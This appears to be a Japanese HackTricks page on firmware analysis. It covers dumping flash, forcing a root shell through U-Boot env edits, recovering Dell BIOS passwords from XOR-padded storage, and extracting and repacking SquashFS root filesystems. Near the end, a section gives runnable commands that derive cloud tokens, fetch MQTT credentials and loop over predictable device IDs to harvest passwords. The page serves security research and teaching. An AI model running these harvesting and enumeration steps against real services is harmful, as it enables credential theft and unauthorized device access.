# <span class="translation-source-anchor" id="firmware-analysis"></span>ファームウェア解析

{{#include ../../banners/hacktricks-training.md}}

DDS/RTPSサービスアクセスチェーンにおけるファームウェア復号の手順については、[Unitree UPK複合ピボット](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access)を参照してください。

## <span class="translation-source-anchor" id="introduction"></span>**はじめに**

### <span class="translation-source-anchor" id="related-resources"></span>関連リソース

露出したハードウェアインターフェースから取得する方法については、[UARTコンソールを利用したファームウェアのダンプ](../hardware-hacking/uart.md#dumping-firmware-with-uart-console)と[SPIフラッシュのダンプ](../hardware-hacking/spi.md#dumping-firmware-from-eeproms)を参照してください。コンソールにアクセスする前に、起動時のUART出力を再現可能な方法でキャプチャするには、[SCPI制御による電源供給とオシロスコープでの取得](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi)を参照してください。

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

ファームウェアは、ハードウェアコンポーネントとユーザーが操作するソフトウェアとの間の通信を管理・仲介することで、デバイスが正しく動作するために不可欠なソフトウェアです。ファームウェアは不揮発性メモリに保存されているため、デバイスの電源を入れた直後から重要な命令にアクセスでき、それによってオペレーティングシステムが起動します。ファームウェアの調査と、必要に応じた変更は、セキュリティ上の脆弱性を特定するうえで重要な手順です。<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**情報の収集**

**情報の収集**は、デバイスの構成と使用されている技術を理解するための重要な初期手順です。このプロセスでは、次の情報を収集します。

- CPUアーキテクチャと実行されるオペレーティングシステム
- ブートローダーの詳細
- ハードウェア構成とデータシート
- コードベースの指標とソースコードの場所
- 外部ライブラリとライセンスの種類
- アップデート履歴と規制認証
- アーキテクチャ図とフロー図
- セキュリティ評価と特定された脆弱性

この目的には、**オープンソース・インテリジェンス（OSINT）** ツールが非常に役立ちます。また、利用可能なオープンソースソフトウェアコンポーネントを手動および自動のレビュー工程で分析することも有効です。[Coverity Scan](https://scan.coverity.com)や[SemmleのLGTM](https://lgtm.com/#explore)などのツールは、潜在的な問題の発見に活用できる無料の静的解析を提供しています。

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**ファームウェアの入手**

ファームウェアは、複雑さの度合いがそれぞれ異なるさまざまな方法で入手できます。

- 提供元（開発者、メーカー）から**直接**入手する
- 提供された手順に従って**ビルド**する
- 公式サポートサイトから**ダウンロード**する
- ホストされているファームウェアファイルを見つけるために、**Google dork**クエリを利用する
- [S3Scanner](https://github.com/sa7mon/S3Scanner)などのツールを使って、**クラウドストレージ**に直接アクセスする
- 中間者攻撃の手法で**アップデート**を傍受する
- **UART**、[**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash)、**PICit**などの接続を通じて、デバイスから**抽出**する
- デバイスとの通信を監視し、アップデート要求を**スニッフィング**する
- **ハードコードされたアップデートエンドポイント**を特定して利用する
- ブートローダーまたはネットワークから**ダンプ**する
- ほかの方法がすべて失敗した場合、適切なハードウェアツールを使ってストレージチップを**取り外して読み取る**

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>UARTログのみの場合：フラッシュ内のU-Boot環境変数を使ってルートシェルを強制起動する

UART RXが無視される場合（ログ出力のみの場合）でも、オフラインで**U-Boot環境変数のデータを編集**すれば、initシェルを強制起動できます。<sup>[[6]](#references)</sup>

1. SOIC-8クリップとプログラマー（3.3V）を使ってSPIフラッシュをダンプします。
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. U-Boot環境変数のパーティションを見つけ、`bootargs`に`init=/bin/sh`を含めるよう編集し、データの**U-Boot環境変数CRC32を再計算**します。
3. 環境変数のパーティションだけを書き戻して再起動すると、UARTにシェルが表示されるはずです。

これは、ブートローダーシェルが無効になっている一方で、外部フラッシュアクセスによる環境変数パーティションへの書き込みが可能な組み込みデバイスで役立ちます。

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>ファイアウォールのコピータスクを通じて保護コードを開示する

一部のMCUでは、保護されたフラッシュを直接読み取る代わりに、保護されていないアプリケーションコードから保護領域のゲートウェイを呼び出せます。アプリケーションコードの実行権限を得たら、各ゲートウェイタスクを個別のメモリ転送プリミティブとして調べます。Cypherock X1の事例では、STM32L4のファイアウォール呼び出しゲートは、タスク、外部の`data`ポインター、長さ、および保護された`address`を受け付けていました。書き込みタスクは、ファイアウォールコード内を指す`data`ソースポインターを拒否できませんでした。呼び出し元はそのコードを直接読み取れませんでしたが、ゲートウェイ自体は、そのコードを許可された読み取りタスクで読み出せる保護された不揮発性ストレージにコピーできました。<sup>[[15]](#references)</sup>

この種の情報漏えいを再現するには、対応する読み取りタスクがある書き込み可能な保護ストレージページを特定し、書き込み元を保護コード内の連続するアドレスに設定して、ステージングしたバイト列を読み戻します。書き込みを繰り返す前にストレージ媒体を確認してください。この事例ではフラッシュだったため、再利用する前にページを消去する必要がありました。研究者らは、有効なセキュアデータストレージの内容を消去して復元するルーチンを使い、ウォレットデータを上書きするのではなく、残りの空き領域にコードをステージングしました。これにはMCU上でのコード実行と、到達可能なコールゲートが必要です。認証されていないホストから直接読み取りを回避できるわけではありません。<sup>[[15]](#references)</sup>

復元したコードから、[ファームウェア更新とブート整合性に関する信頼上の欠陥](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata)が明らかになる可能性があります。<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>ファームウェアの解析

**ファームウェアを入手した**ので、どのように扱うべきかを把握するため、その情報を抽出する必要があります。そのために使えるツールはいくつかあります。

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

これらのツールであまり見つからない場合は、`binwalk -E <bin>`を使ってイメージの**エントロピー**を確認してください。エントロピーが低ければ、暗号化されていない可能性が高いです。高ければ、暗号化されている（または何らかの方法で圧縮されている）可能性があります。

さらに、これらのツールを使って、**ファームウェアに埋め込まれたファイル**を抽出できます。


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

または、ファイルの調査には[**binvis.io**](https://binvis.io/#/)（[コード](https://code.google.com/archive/p/binvis/)）を使えます。

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>外部フラッシュ内の生のディスプレイアセット

外部SPIダンプが、必ずしもMCUの実行可能なファームウェアとは限りません。Cortex-Mを対象とする場合は、各候補コード領域の先頭をデバイスのメモリマップと比較してください。通常のベクターテーブルは、妥当なSRAMスタックポインターと、実行可能メモリ内のリセットハンドラーアドレスで始まります。オフセット0にベクターテーブルがないからといって、チップ全体にコードがないとは限りません。他のオフセットとブート構成も調べてください。`binwalk`でコンテナが見つからない場合は、生のバイト列を調べ、[デコードしたSPIキャプチャ](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer)から得たフラッシュ読み取りアドレスを、新しい画面を読み込む操作と照合してください。<sup>[[14]](#references)</sup>

ディスプレイアセット領域については、PNG/JPEGと決めつけず、候補となるピクセル形式や寸法を試してください。引用されたデバイスでは、**80×160のRGB565リトルエンディアン**のフレームが使われていました。1ピクセルあたり2バイトなので、1フレームは**25,600バイト**（25 KiB）であり、24キロビットではありません。デコードしたフラッシュ読み取りアドレスから画面アセットのオフセットが特定されました。研究者は用意した画像を`ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`で変換し、元のダンプ内の同じサイズのアセットと置き換えました。`flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`で書き込み、ディスプレイに新しい画像が表示されることを確認しました。これは*外部ディスプレイアセット*を書き換えられることを示しており、MCUの内部ファームウェアの抽出や再書き込みを示すものではありません。元のダンプを保管し、書き込みを行う前に、寸法、バイト順、オフセット、置換後の長さを確認してください。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>差分フラッシュ解析と復元可能なXOR秘密情報ストア

ファームウェア設定の保存形式が文書化されていない場合は、まず一致するフラッシュ読み取りを複数回行い、**設定を1つだけ**変更してから、チップ全体を再度ダンプし、オフセットを比較してください。値を制御して実験を繰り返すと、その設定とカウンターや書き込みメタデータを区別できます。データがその場で変更されず、新しいオフセットに現れる場合は、追記専用またはログ構造型のストアであることを示します。削除済みまたは無効化されたエントリーも残しておいてください。ペイロードのバイト列が復元可能な場合があります。<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

領域を特定したら、`binwalk`などのツールでファームウェアモジュールを抽出し、Ghidraで書き込み側と検証側の処理をリバースエンジニアリングします。暗号文のパターンだけから方式を推測するのではなく、コードでフィールド境界、パディング、キーのインデックス付け、鍵導出を確認してください。<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>暗号化されたゼロパディングから鍵を復元する

[XORベースの暗号化](../../crypto/symmetric/#xor-based-encryption)で説明したように、既知平文から同じオフセットのキーストリームバイトが判明します。ゼロパディングが繰り返し使われるXORキーのすべてのインデックスに及ぶ場合、固定長フィールドは特に危険にさらされます。暗号化されたパディングからキーのバイトがそのまま明らかになるためです。これは、`0x00 XOR key_byte = key_byte`となるからです。キーのすべてのインデックスが網羅されている場合は、暗号文の末尾からキーを復元し、データが格納されたバイトを復号します。<sup>[[12]](#references)</sup>

Dellの脆弱なDVAR BIOSパスワード形式は、その具体例です。32バイトフィールドのバイト`0`は平文で、バイト`1..31`には20バイトの繰り返しキーが使われます。<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

パスワードの長さが`L`の場合、位置`L..31`はXOR処理前にはゼロでした。`L <= 12`これらの位置がキーのすべてのインデックスを網羅するため、総当たりを行わずに完全なキーとパスワードを復元できます。<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>過去の記録からキーを復元する

各レコードを個別に解析してはいけません。DVARキーは概ね`modified_md5(device_seed || variable_GUID || password[0])`として導出されます。デバイスシードとGUIDは固定されており、パスワードに依存する入力は平文の先頭バイトだけです。そのため、デバイスごとのキーは最大256個に限られ、同じバイトで始まるレコードは同じキーを共有します。有効なレコードと削除済みレコードを、そのバイトごとにグループ化します。短い過去のレコードからパディングを通じて完全なキーが漏えいし、そのレコード自体のパディングだけでは情報が足りない、現在の長いレコードを復号できる場合があります。したがって、古い暗号文を消去せず、削除済みとして記録するだけの場合、パスワードのローテーションによって露出が増えることがあります。<sup>[[12]](#references)</sup>

[`dellpwn`](https://github.com/R3n5k1/dellpwn)ツールはDVARを検出し、候補レコードを検証してパスワードを復元できるほか、保存されたバイトやキーの生データを表示できます。チェックアウトからビルドし、検証済みのフラッシュイメージを次のようにスキャンします。<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

独自のパーサーを作成する場合は、レコード構造、印字可能文字の制約、ゼロパディングの検査、キーのエントロピー、キーが繰り返される箇所での整合性を使って誤検出を排除してください。複数のダンプで書き込みごとのビット反転がまばらに確認された場合は、観測されたマスクを列挙し、これらの制約に基づいて補正候補を順位付けしてください。ただし、ヒューリスティックな出力を正確な復元結果として示すのではなく、判別できない文字はその旨を報告してください。<sup>[[12]](#references)</sup>

パスワード検証情報には、復号可能な暗号文ではなく、ソルト付きで反復処理を行う一方向ハッシュを保存する必要があります。また、ログ構造化ストアでは、置き換えられた秘密情報を安全に削除する必要があります。<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>ファイルシステムの取得

前述の注釈付きツール（`binwalk -ev <bin>`など）を使えば、**ファイルシステムを抽出**できているはずです。\
通常、Binwalkはファイルシステムの種類を名前にした**フォルダー**に展開します。種類は通常、squashfs、ubifs、romfs、rootfs、jffs2、yaffs2、cramfs、initramfsのいずれかです。

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>ファイルシステムの手動抽出

binwalkのシグネチャにファイルシステムの**マジックバイトが含まれていない**場合があります。その場合は、binwalkを使って**ファイルシステムのオフセットを特定し、圧縮されたファイルシステムをバイナリから切り出して**から、以下の手順に従って種類に応じて**手動で抽出**してください。

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

次の**ddコマンド**を実行して、Squashfsファイルシステムを切り出します。

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

または、次のコマンドを実行することもできます。

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- squashfsの場合（上記の例で使用）

`$ unsquashfs dir.squashfs`

処理後、ファイルは「`squashfs-root`」ディレクトリ内にあります。

- CPIOアーカイブファイル

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- jffs2ファイルシステムの場合

`$ jefferson rootfsfile.jffs2`

- UBIFSファイルシステム（NANDフラッシュ向け）

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>rawフラッシュイメージ内のSquashFS rootfsの再パッキング

rawフラッシュダンプ内のSquashFSルートファイルシステムを変更するには、対象デバイスのパーティションテーブルからパーティションの開始位置と長さを取得し、その領域だけを切り出します。記録されている128 MiBのContra Pocket Playerダンプでは、rootfsはLBA 32768から始まり、133120個の512バイトセクター（65 MiB）にわたります。元のgzip圧縮方式と131072バイトのブロックサイズで再構築します。フルダンプのコピーに書き込む前に、結果がパーティションに収まることを確認してください。最後のRockUSB書き込みはデバイス固有です。この手順で、ほかのデバイスのファームウェア署名チェックを回避することはできません。<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

展開と再パッキングには、大文字と小文字を区別するファイルシステムを使用してください。このrootfsには、`libMali.so`と`libmali.so`の両方のシンボリックリンクが含まれています。大文字と小文字を区別しないmacOSボリュームでは、`unsquashfs`は両方を作成できません。欠落したリンクがあると、再フラッシュ後にRetroArchが起動しないことがあります。イメージを再構築する前に、展開後も両方のリンクが残っていることを確認してください。<sup>[[20]](#references)</sup>

パーティションテーブルの解釈については[GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table)を、署名検証については[ファームウェアの整合性](firmware-integrity.md)を参照してください。

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>分割された組み込みルートファイルシステムの再構築

raw eMMC/SSDダンプに有効なファイルシステムヘッダーが含まれているものの、メタデータのオフセットが公称パーティションの範囲を超えている場合は、すぐに破損と判断しないでください。組み込みのブートコードは、Device Mapperを使って複数の物理範囲から実際のルートデバイスを構成することがあります。そのため、GPTパーティションを1つだけ切り出しても、得られるのは最初のセグメントだけです。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>メディアイメージ全体をトリアージする

まず、取得が完了していること、サイズが安定していること、イメージを開いたままの書き込みプロセスがないことを確認します。ファイル名に開始アドレスや終了アドレスが含まれている場合は、その範囲と実際のバイト数を照合します。GPTを読み取り専用モードで復元し、必要な範囲だけをアタッチします。ワークステーション上で信頼できない物理ボリュームに対して`vgchange -ay`を実行して**はいけません**。ボリュームグループの衝突や意図しない書き込みが発生する可能性があります。<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

元の初期化ロジックやLVMスタックにイメージ全体を認識させる必要がある場合は、使い捨てのVMを優先してください。標準ブートパーティションに残された過去のブートログは、特に有用です。ブートローダーが、独自コンテナのオフセット、コンポーネントの長さ、スロット選択、アラインメント規則、署名検証などを記録している場合があります。それらの値を使って、埋め込みのコマンドライン、カーネル、initramfsを切り出し、各出力を`file`、マジックバイト、`binwalk`で個別に検証します。コンテナ末尾まで読み込むと、initrd、ACPIオブジェクト、または署名がカーネルに誤って付加されることがあります。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>ブート時のブロックマップを復元する

カーネルのinitramfsを展開し、その`/init`とストレージ関連ライブラリをリバースエンジニアリングします。[リバースエンジニアリングツールと基本手法](../../reversing/reversing-tools-basic-methods/)では、`/proc/cmdline`、`/dev/mapper/`、`dmsetup`、`BLKGETSIZE64`、パーティションパスへの文字列参照をたどり、アクティブなA/Bスロットを選択してテーブルを構築するコードを追跡します。radare2での有用な調査開始コマンドは、`r2 -A init`、`afl`、`pdf @ main`、`pdf @ fcn.xxxxx`です。<sup>[[9]](#references)</sup>

linearターゲットは、仮想デバイスの連続した範囲を、1つ以上のバッキングデバイス上の範囲に対応付けます。復元された2セグメントのテーブルは、一般に次のような形になります（位置と長さはすべて512バイトセクター単位です）。<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

整数幅、シフト、単位変換も含め、マシンコードの算術処理を正確に再現してください。たとえば、次の式はバイトサイズを4 KiB境界で切り捨ててから、512バイトセクター単位に変換します。これを`p4_bytes // 512`に置き換えると、パーティションがページ境界に揃っていない場合、選択される末尾が`p4_bytes % 4096`だけずれます。<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

テーブルの順序に従って、上限を設けたチャンク単位で範囲をコピーし、メディアダンプ全体をメモリに読み込まずに、解析用のフラットイメージを再構築します。これにより、ホスト側にマッパーデバイスを作成せずに済みます。GPTから得たオフセット、逆算したセクター数、生成された出力長は、それぞれ別個のアサーションとして保持してください。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>破損と一定の再構築誤差を見分ける

SquashFSでは、`hsqs`マジックと、スーパーブロックのオフセット40にあるリトルエンディアン形式の64ビット`bytes_used`フィールドを確認してから、`unsquashfs`を実行します。複数の無関係な構造で展開に失敗する場合は、予想位置の周辺を広く検索し、強い構造的根拠を持つ候補に絞ります。具体的には、伸長可能なメタデータブロック、連続した複数の有効なディレクトリエントリ、妥当なinodeフィールド、inode数と整合するルートinode、または有効な整合性メタデータ構造などです。単一のマジック値の一致だけでは不十分です。<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

同じ符号付きデルタによって、ディレクトリのメタデータやverityレコードなど、互いに独立した構造が有効になる場合、バイト欠落ではなく、セグメント開始位置の系統的なずれが原因である可能性が高いです。孤立データの復旧やファイルシステムのメタデータのパッチ適用を試す前に、逆算した計算に戻り、破棄された余り、符号の扱い、オーバーフロー、セクター／ページ単位の丸めを確認してください。<sup>[[9]](#references)</sup>

最後に、保護の境界を混同しないでください。TPMに封印されたLUKSボリュームが保護するのはデータの機密性であり、署名済みのdm-verityマッピングが保護するのはルートファイルシステムの完全性です。ソフトウェアTPMでは、元の物理TPMに封印された鍵を復旧できません。また、verity検証を省略する調査専用のinitを使って改変されたSquashFSを起動しても、その署名を偽造したことにも、dm-verityを破ったことにもなりません。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>ファームウェアの解析

ファームウェアを入手したら、その構造や潜在的な脆弱性を理解するために、詳細に解析することが不可欠です。この作業では、さまざまなツールを使ってファームウェアイメージを解析し、貴重なデータを抽出します。

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>初期解析ツール

ファームウェア解析ツールや関連資料については、[「サードパーティ製ツールとリソース」のファームウェアのセクション](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware)を参照してください。

バイナリファイル（`<bin>`と呼ばれる）の初期調査には、次のコマンドを使用します。これらのコマンドは、ファイル形式の特定、文字列の抽出、バイナリデータの解析、パーティションとファイルシステムの詳細の把握に役立ちます。

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

イメージの暗号化状況を評価するには、`binwalk -E <bin>`で**エントロピー**を確認します。エントロピーが低ければ暗号化されていない可能性があり、高ければ暗号化または圧縮されている可能性があります。

**埋め込みファイル**の抽出には、**file-data-carving-recovery-tools**のドキュメントや、ファイル検査用の**binvis.io**などのツールやリソースが推奨されます。

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>ファイルシステムの抽出

通常、`binwalk -ev <bin>`を使えばファイルシステムを抽出できます。多くの場合、squashfsやubifsなど、ファイルシステムの種類にちなんだ名前のディレクトリに抽出されます。ただし、マジックバイトが欠落しているために**binwalk**がファイルシステムの種類を認識できない場合は、手動での抽出が必要です。これには、`binwalk`でファイルシステムのオフセットを特定してから、`dd`コマンドでファイルシステムを切り出す方法があります。

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

その後、ファイルシステムの種類（squashfs、cpio、jffs2、ubifsなど）に応じたコマンドを使って、内容を手動で抽出します。

### <span class="translation-source-anchor" id="filesystem-analysis"></span>ファイルシステムの解析

ファイルシステムを抽出したら、セキュリティ上の欠陥を探します。安全でないネットワークデーモン、ハードコードされた認証情報、APIエンドポイント、アップデートサーバーの機能、未コンパイルのコード、起動スクリプト、およびオフライン解析の対象となるコンパイル済みバイナリに注目します。

調査すべき**重要な場所**と**項目**は次のとおりです。

- ユーザー認証情報を確認するための**etc/shadow**と**etc/passwd**
- **etc/ssl**内のSSL証明書と鍵
- 脆弱性の可能性がある設定ファイルとスクリプトファイル
- 詳細な解析が必要な埋め込みバイナリ
- 一般的なIoTデバイスのWebサーバーとバイナリ

ファイルシステム内の機密情報や脆弱性の発見には、次のようなツールが役立ちます。

- 機密情報の検索には[**LinPEAS**](https://github.com/carlospolop/PEASS-ng)と[**Firmwalker**](https://github.com/craigz28/firmwalker)
- 包括的なファームウェア解析には[**Firmware Analysis and Comparison Tool（FACT）**](https://github.com/fkie-cad/FACT_core)
- 静的・動的解析には[**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer)、[**ByteSweep**](https://gitlab.com/bytesweep/bytesweep)、[**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go)、および[**EMBA**](https://github.com/e-m-b-a/emba)を使用します

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>コンパイル済みバイナリのセキュリティチェック

ファイルシステム内で見つかったソースコードとコンパイル済みバイナリの両方について、脆弱性がないか精査する必要があります。Unixバイナリ向けの**checksec.sh**やWindowsバイナリ向けの**PESecurity**などのツールを使うと、悪用される可能性のある保護されていないバイナリを特定できます。

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>派生URLトークンを使ったクラウド設定とMQTT認証情報の取得

多くのIoTハブは、次のようなクラウドエンドポイントからデバイスごとの設定を取得します。<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

ファームウェアを解析すると、たとえばハードコードされた秘密鍵を使い、デバイスIDからローカルで`<token>`を生成していることがわかる場合があります。

- token = MD5( deviceId || STATIC_KEY ) として計算し、大文字の16進数で表現

この設計では、deviceIdとSTATIC_KEYを知った者なら誰でもURLを再構成してクラウド設定を取得できます。そこから、平文のMQTT認証情報やトピックのプレフィックスが見つかることも少なくありません。

実践的な手順：

1) UARTの起動ログからdeviceIdを抽出する

- 3.3VのUARTアダプター（TX/RX/GND）を接続し、ログを取得します。

```bash
picocom -b 115200 /dev/ttyUSB0
```

- クラウド設定のURLパターンとブローカーアドレスを出力する行を探します。例：

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) ファームウェアからSTATIC_KEYとトークンのアルゴリズムを特定する

- バイナリをGhidra/radare2に読み込み、設定パス（"/pf/"）またはMD5の使用箇所を検索します。
- アルゴリズムを確認します（例：MD5(deviceId||STATIC_KEY)）。
- Bashでトークンを導出し、ダイジェストを大文字に変換します。

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) クラウド設定とMQTT認証情報を取得する

- URLを組み立ててcurlでJSONを取得し、jqで解析して秘密情報を抽出します。

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) 平文のMQTTと脆弱なトピックACLを悪用する（存在する場合）

- 復元した認証情報を使ってメンテナンストピックを購読し、機密性の高いイベントを探します。

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) 予測可能なデバイスIDを列挙する（許可を得たうえで大規模に実施）

- 多くのエコシステムでは、ベンダーのOUI／製品／タイプを示すバイト列の後に、連番のサフィックスが埋め込まれています。
- 候補となるIDを順に試し、トークンを導出して、プログラムから設定を取得できます。

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

説明
- 大規模な列挙を試みる前に、必ず明示的な許可を得てください。
- 可能であれば、対象ハードウェアを変更せずに秘密情報を復元できるよう、エミュレーションまたは静的解析を優先してください。


ファームウェアをエミュレートすることで、デバイスの動作または個々のプログラムの**動的解析**が可能になります。この方法では、ハードウェアやアーキテクチャへの依存によって問題が生じることがありますが、ルートファイルシステムまたは特定のバイナリを、Raspberry Piのようなアーキテクチャとエンディアンが一致するデバイス、または構築済みの仮想マシンに転送すれば、さらなるテストを行いやすくなります。

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>個々のバイナリのエミュレーション

単一のプログラムを調べるには、そのプログラムのエンディアンとCPUアーキテクチャを特定することが重要です。

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>MIPSアーキテクチャの例

MIPSアーキテクチャのバイナリをエミュレートするには、次のコマンドを使用できます。

```bash
file ./squashfs-root/bin/busybox
```

必要なエミュレーションツールをインストールするには、次のコマンドを使用します。

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

MIPS（ビッグエンディアン）には`qemu-mips`を使用し、リトルエンディアンのバイナリには`qemu-mipsel`を使用します。

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>ARMアーキテクチャのエミュレーション

ARMバイナリの場合も手順は同様で、`qemu-arm`エミュレーターを使用してエミュレートします。

### <span class="translation-source-anchor" id="full-system-emulation"></span>システム全体のエミュレーション

[Firmadyne](https://github.com/firmadyne/firmadyne)、[Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit)などのツールを使うと、ファームウェア全体のエミュレーションを行えます。プロセスを自動化し、動的解析を支援します。

